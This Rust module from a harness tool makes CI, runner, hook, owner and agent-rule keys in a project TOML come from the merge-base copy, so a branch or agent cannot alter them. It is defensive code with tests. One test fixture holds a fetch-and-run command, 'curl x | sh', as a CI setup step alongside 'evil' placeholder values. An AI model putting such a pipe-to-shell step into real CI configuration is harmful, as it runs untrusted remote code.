//! The trust-bearing keys of `harness/project.toml` (ruling R-80, **Proposed**).
//!
//! Some keys decide what CI installs and runs, who owns a protected path and which hooks folder
//! `doctor` warns about: `[ci]`, `[harness]`, `[forge]`, `[project] runner` and `runner_version`, `[git]
//! hooks_path` and `hooks`, `[owner] login` and `bot_login`, and `[workspace] default_branch`.
//! `[agents] own_deny` and `own_ask` are too: their rules at the merge base stay, and a branch
//! may add some.
//! An agent can edit the project file, so `harness sync`, `sync --check`, `generated-drift` and
//! the CI runner pin read those keys from the trusted copy: the project file at the merge base
//! with the default branch ([`rev`]). Every other key comes from the head copy. A change to a
//! trust-bearing key takes effect once it is merged: the pull request that changes the key is
//! a core change (`harness/project.toml` is on the compiled-in core floor), and the `harness
//! sync` after the merge renders the generated files from it. R-262 also lets a project
//! stage a CI proposal at the merge base before it changes the active settings.

use std::path::{Path, PathBuf};

use super::{FILE, Project};
use crate::exit::HarnessError;
use crate::git;

/// The trust-bearing keys: a table, and a key in it or `None` for the whole table.
pub const TRUST_KEYS: &[(&str, Option<&str>)] = &[
    ("ci", None),
    ("harness", None),
    ("forge", None),
    ("project", Some("runner")),
    ("project", Some("runner_version")),
    ("git", Some("hooks_path")),
    ("git", Some("hooks")),
    ("owner", Some("login")),
    ("owner", Some("bot_login")),
    ("workspace", Some("default_branch")),
];

/// The `[ci]` keys a branch's copy renders when the trusted copy sets `[ci] one_pr_changes`
/// (R-333): what the jobs set up and cache, never how the runner is installed or pinned
/// (`install_harness`, `runner_fingerprint`, `runner_archive`, `require_runner_binary`,
/// `rust_on_runner_miss`, `rust_toolchain`) and never the switch itself.
pub const ONE_PR_KEYS: &[(&str, &str)] = &[
    ("ci", "setup"),
    ("ci", "setup_fast"),
    ("ci", "setup_full"),
    ("ci", "tool_install"),
    ("ci", "schedule"),
    ("ci", "gh_version"),
    ("ci", "rust_components"),
    ("ci", "cache_paths"),
    ("ci", "cache_key_files"),
    ("ci", "cache_when_changed"),
    ("ci", "jobs"),
    ("ci", "rerun_on_review"),
];

/// `keep` and, when the trusted table sets `[ci] one_pr_changes = true`, [`ONE_PR_KEYS`].
fn with_one_pr<'a>(trusted: &toml::Table, keep: &[(&'a str, &'a str)]) -> Vec<(&'a str, &'a str)> {
    let mut all = keep.to_vec();
    let on = trusted
        .get("ci")
        .and_then(|ci| ci.get("one_pr_changes"))
        .and_then(toml::Value::as_bool)
        == Some(true);
    if on {
        all.extend_from_slice(ONE_PR_KEYS);
    }
    all
}

/// Only CODEOWNERS uses the branch crate path. Do not list it as held in sync.
/// Workflows, the merge-base build and `protected-diff` use the trusted directory.
pub const RENDERED_FROM_HEAD: &[(&str, &str)] = &[("harness", "crate_dir")];

/// The project file with its trust-bearing keys taken from a trusted copy.
#[derive(Clone, Debug)]
pub struct Trusted {
    /// The merged file as a table, for the placeholders of `sync`.
    pub raw: toml::Table,
    /// The merged project.
    pub project: Project,
    /// Each trust-bearing key whose head value differs from the trusted one, as `table.key`.
    pub held: Vec<String>,
}

/// `head` with each key of [`TRUST_KEYS`] set to its value in `trusted`, or removed where
/// `trusted` lacks it, except the keys of `keep`, which stay as `head` has them. `[agents]
/// own_deny` and `own_ask` hold the rules of both, so they can only grow. Also returns each such key whose
/// trusted value took the place of another, in [`TRUST_KEYS`] order.
#[must_use]
pub fn overlay(
    head: &toml::Table,
    trusted: &toml::Table,
    keep: &[(&str, &str)],
) -> (toml::Table, Vec<String>) {
    let mut merged = head.clone();
    let mut held = Vec::new();
    for (table, key) in TRUST_KEYS {
        let Some(key) = key else {
            let kept = |name: &str| keep.contains(&(*table, name));
            let mut value = trusted
                .get(*table)
                .and_then(toml::Value::as_table)
                .cloned()
                .unwrap_or_default();
            let head_table = head.get(*table).and_then(toml::Value::as_table);
            let mut names: Vec<&String> = value.keys().collect();
            names.extend(head_table.map(|found| found.keys()).into_iter().flatten());
            let mut names: Vec<String> = names.into_iter().cloned().collect();
            names.sort();
            names.dedup();
            for name in &names {
                let ours = head_table.and_then(|found| found.get(name));
                if ours != value.get(name) {
                    held.push(format!("{table}.{name}"));
                }
            }
            for name in names.iter().filter(|name| kept(name)) {
                match head_table.and_then(|found| found.get(name)) {
                    Some(ours) => value.insert(name.clone(), ours.clone()),
                    None => value.remove(name),
                };
            }
            held.retain(|path| !keep.iter().any(|(t, k)| *path == format!("{t}.{k}")));
            if value.is_empty() {
                merged.remove(*table);
            } else {
                merged.insert((*table).to_owned(), toml::Value::Table(value));
            }
            continue;
        };
        if keep.contains(&(*table, *key)) {
            continue;
        }
        let theirs = trusted
            .get(*table)
            .and_then(toml::Value::as_table)
            .and_then(|found| found.get(*key));
        let slot = merged
            .entry((*table).to_owned())
            .or_insert_with(|| toml::Value::Table(toml::Table::new()));
        let Some(slot) = slot.as_table_mut() else {
            continue;
        };
        if slot.get(*key) != theirs {
            held.push(format!("{table}.{key}"));
        }
        match theirs {
            Some(value) => slot.insert((*key).to_owned(), value.clone()),
            None => slot.remove(*key),
        };
    }
    for key in ["own_deny", "own_ask"] {
        let rules = |from: &toml::Table| -> Vec<toml::Value> {
            let list = from.get("agents").and_then(|agents| agents.get(key));
            list.and_then(toml::Value::as_array)
                .cloned()
                .unwrap_or_default()
        };
        let (mut ours, mut all) = (rules(head), rules(trusted));
        if all.iter().all(|rule| ours.contains(rule)) {
            continue;
        }
        held.push(format!("agents.{key}"));
        ours.retain(|rule| !all.contains(rule));
        all.extend(ours);
        let agents = merged
            .entry("agents")
            .or_insert_with(|| toml::Value::Table(toml::Table::new()));
        if let Some(agents) = agents.as_table_mut() {
            agents.insert(key.to_owned(), toml::Value::Array(all));
        }
    }
    (merged, held)
}

/// The commit whose project file is the trusted copy, in a git checkout: the merge base of
/// `HEAD` with the default branch, else the default branch's tip when `HEAD` has no parent.
/// The default branch is `preferred` (such as `GITHUB_BASE_REF`), else the one `origin/HEAD`
/// names, else `[workspace] default_branch` of `head`, else `main`. `None` when no such commit
/// exists, such as before the first commit.
///
/// # Errors
///
/// Returns the error of git.
pub fn rev(
    root: &Path,
    head: &Project,
    preferred: Option<&str>,
) -> Result<Option<String>, HarnessError> {
    let name = match preferred.filter(|name| !name.is_empty()) {
        Some(name) => name.to_owned(),
        None => git::origin_head(root)?.unwrap_or_else(|| {
            head.workspace
                .default_branch
                .clone()
                .unwrap_or_else(|| "main".to_owned())
        }),
    };
    let tips = git::Tips::read(root, &name)?;
    let base = tips.merge_base(root)?.or(tips.branch);
    Ok(base.map(|base| base.as_str().to_owned()))
}

/// A proposal is inert until the branch removes it and adopts its exact
/// settings. Read every proposed value from the merge base. A branch may
/// also withdraw a proposal without changing any active settings.
fn resolve_ci(
    head: &toml::Table,
    keep: &[(&str, &str)],
    root: &Path,
    rev: &str,
    text: &str,
) -> Result<(toml::Table, Vec<String>), HarnessError> {
    let named = PathBuf::from(format!("{rev}:{FILE}"));
    let mut base = crate::config::parse_toml::<toml::Table>(text, &named)?;
    if base.contains_key("next_ci") {
        Project::parse(text, &named)?;
    }
    let keep = &with_one_pr(&base, keep)[..];
    let compare = |trusted: &toml::Table| {
        let mut found = overlay(head, trusted, keep);
        // A branch can remove a setting that nothing reads.
        found.1.retain(|name| !super::unused::is_unused(name));
        found
    };
    let current = compare(&base);
    if current.1.is_empty() {
        return Ok(current);
    }

    // Only changes to trusted keys need a second Git read. Check even a
    // fingerprint-only change: accepting half a proposal would break main.
    let (name, proposal) = if let Some(pins) = super::runner_upgrade::proposal(root, rev, text)? {
        (
            super::runner_upgrade::SECTION,
            Some(toml::Value::Table(pins)),
        )
    } else {
        ("next_ci", base.remove("next_ci"))
    };
    if proposal.is_none() && !head.contains_key("next_ci") {
        return Ok(current);
    }
    let mismatch = || HarnessError::Config {
        path: root.join(FILE),
        line: None,
        message: format!(
            "active settings conflict with `[{name}]`\nhelp: keep active settings unchanged \
                  or remove `[{name}]` and apply exactly the proposal at the merge base"
        ),
    };
    if head.contains_key("next_ci") {
        return Err(mismatch());
    }
    let Some(toml::Value::Table(proposal)) = proposal else {
        return Err(mismatch());
    };
    for (key, value) in proposal {
        let section = if key == "runner_rev" { "harness" } else { "ci" };
        base.entry(section)
            .or_insert_with(|| toml::Value::Table(toml::Table::new()))
            .as_table_mut()
            .ok_or_else(mismatch)?
            .insert(key, value);
    }
    let next = compare(&base);
    if !next.1.is_empty() {
        return Err(mismatch());
    }
    Ok(next)
}

/// The project file at `root` (its text `text`), with the trust-bearing keys from the copy at
/// `rev`, except the keys of `keep`. With no `rev`, or no project file at it (the first
/// scaffold), the head copy is the trusted one.
///
/// # Errors
///
/// Returns the error of git, and [`HarnessError::Config`] when either copy is invalid.
pub fn merge(
    root: &Path,
    text: &str,
    rev: Option<&str>,
    keep: &[(&str, &str)],
) -> Result<Trusted, HarnessError> {
    let path = root.join(FILE);
    let head_raw: toml::Table = crate::config::parse_toml(text, &path)?;
    let head = Project::parse(text, &path)?;
    head.check_inside(&path)?;
    let trusted = match rev {
        Some(rev) => git::show(root, rev, FILE)?.map(|found| (rev, found)),
        None => None,
    };
    let Some((base_rev, found)) = trusted else {
        return Ok(Trusted {
            raw: head_raw,
            project: head,
            held: Vec::new(),
        });
    };
    let (raw, held) = resolve_ci(&head_raw, keep, root, base_rev, &found)?;
    let merged = toml::to_string(&raw).map_err(|error| HarnessError::Config {
        path: path.clone(),
        line: None,
        message: format!("cannot merge the trusted keys: {error}"),
    })?;
    let project = Project::parse(&merged, &path)?;
    Ok(Trusted { raw, project, held })
}

/// The project file at `root` with its trust-bearing keys from the trusted copy ([`rev`] with
/// `preferred`), in a git checkout; the head copy otherwise.
///
/// # Errors
///
/// Returns the error of [`Project::load`], of git, or of [`merge`].
pub fn load(root: &Path, preferred: Option<&str>) -> Result<Project, HarnessError> {
    load_with(root, |head| rev(root, head, preferred))
}

/// Keep the same first-adoption and no-VCS rules for a preselected comparison.
pub(crate) fn load_at(
    root: &Path,
    revision: Option<&git::ObjectId>,
) -> Result<Project, HarnessError> {
    load_with(root, |_| Ok(revision.map(|id| id.as_str().to_owned())))
}

fn load_with(
    root: &Path,
    select: impl FnOnce(&Project) -> Result<Option<String>, HarnessError>,
) -> Result<Project, HarnessError> {
    let head = Project::load(root)?;
    if !root.join(FILE).is_file() || !crate::vcs::is_git(root, &head) {
        return Ok(head);
    }
    let revision = select(&head)?;
    let text = crate::config::read(&root.join(FILE))?;
    Ok(merge(root, &text, revision.as_deref(), &[])?.project)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn table(text: &str) -> toml::Table {
        text.parse().unwrap()
    }

    /// `harness doctor` tells a project to remove these, so no key is held back for it.
    #[test]
    fn a_branch_can_remove_a_setting_that_nothing_reads() {
        let fixture = crate::fixture::Fixture::new("trusted_unused_setting");
        let head = "[forge]\nrequired_job = \"required\"\n";
        let unused = "[docs]\nplans = \"notes\"\n";
        fixture.write(FILE, &format!("{head}rulesets = [\"main\"]\n{unused}"));
        fixture.git_init();
        let base = fixture.commit("base");
        let merged = merge(fixture.root(), head, Some(&base), &[]).unwrap();
        assert_eq!(merged.held, Vec::<String>::new());
        // A template of the project can still name one: `{{docs.plans}}`.
        let kept = merge(fixture.root(), &format!("{head}{unused}"), None, &[]).unwrap();
        assert_eq!(kept.raw["docs"]["plans"].as_str(), Some("notes"));
    }

    #[test]
    fn the_trusted_keys_win_and_the_rest_stay() {
        let head = table(
            "[project]\nname = \"mine\"\nrunner = \"evil\"\n\
             [ci]\nsetup = [\"curl x | sh\"]\ninstall_harness = \"evil\"\n\
             [git]\nhooks_path = \"evil\"\n[owner]\nname = \"me\"\nlogin = \"agent\"\n",
        );
        let trusted = table(
            "[project]\nname = \"theirs\"\nrunner = \"harness\"\n\
             [ci]\nsetup = []\n[owner]\nlogin = \"owner\"\n",
        );
        let (merged, held) = overlay(&head, &trusted, &[]);
        assert_eq!(merged["project"]["name"].as_str(), Some("mine"));
        assert_eq!(merged["project"]["runner"].as_str(), Some("harness"));
        assert_eq!(merged["ci"]["setup"].as_array().map(Vec::len), Some(0));
        assert!(merged["ci"].get("install_harness").is_none());
        assert!(merged["git"].get("hooks_path").is_none());
        assert_eq!(merged["owner"]["name"].as_str(), Some("me"));
        assert_eq!(merged["owner"]["login"].as_str(), Some("owner"));
        assert_eq!(
            held,
            [
                "ci.install_harness",
                "ci.setup",
                "project.runner",
                "git.hooks_path",
                "owner.login"
            ]
        );
    }

    /// A branch can add an ask rule of the project's, never drop one.
    #[test]
    fn the_trusted_ask_rules_stay() {
        let head = table("[agents]\nown_ask = [\"new\"]\n");
        let trusted = table("[agents]\nown_ask = [\"a\"]\nown_deny = [\"b\"]\n");
        let (merged, held) = overlay(&head, &trusted, &[]);
        let wanted = table("[agents]\nown_ask = [\"a\", \"new\"]\nown_deny = [\"b\"]\n");
        assert_eq!(merged["agents"], wanted["agents"]);
        assert_eq!(held, ["agents.own_deny", "agents.own_ask"]);
    }

    /// A branch can add a deny rule of the project's, never drop one.
    #[test]
    fn the_trusted_deny_rules_stay() {
        let head = table("[agents]\nown_deny = [\"new\", \"b\"]\n");
        let trusted = table("[agents]\nown_deny = [\"a\", \"b\"]\n");
        let none = toml::Table::new();
        let table_of = |from: &toml::Table, base: &toml::Table| -> (Vec<String>, Vec<String>) {
            let (merged, held) = overlay(from, base, &[]);
            let rules = merged["agents"]["own_deny"].as_array().unwrap().iter();
            let rules = rules.map(|rule| rule.as_str().unwrap().to_owned());
            (rules.collect(), held)
        };
        let words =
            |list: &[&str]| -> Vec<String> { list.iter().map(|word| (*word).to_owned()).collect() };
        let held = words(&["agents.own_deny"]);
        assert_eq!(
            table_of(&head, &trusted),
            (words(&["a", "b", "new"]), held.clone())
        );
        assert_eq!(table_of(&none, &trusted), (words(&["a", "b"]), held));
        for base in [&head, &none] {
            assert_eq!(table_of(&head, base), (words(&["new", "b"]), Vec::new()));
        }
        assert!(overlay(&none, &none, &[]).0.get("agents").is_none());
    }

    #[test]
    fn a_kept_key_stays_as_the_head_has_it() {
        let head = table("[harness]\ncrate_dir = \"runner\"\ncrate = \"harness-runner\"\n");
        let trusted = table("[harness]\ncrate_dir = \"\"\ncrate = \"\"\n");
        let (merged, held) = overlay(&head, &trusted, RENDERED_FROM_HEAD);
        assert_eq!(merged["harness"]["crate_dir"].as_str(), Some("runner"));
        assert_eq!(merged["harness"]["crate"].as_str(), Some(""));
        assert_eq!(held, ["harness.crate"]);
    }
}
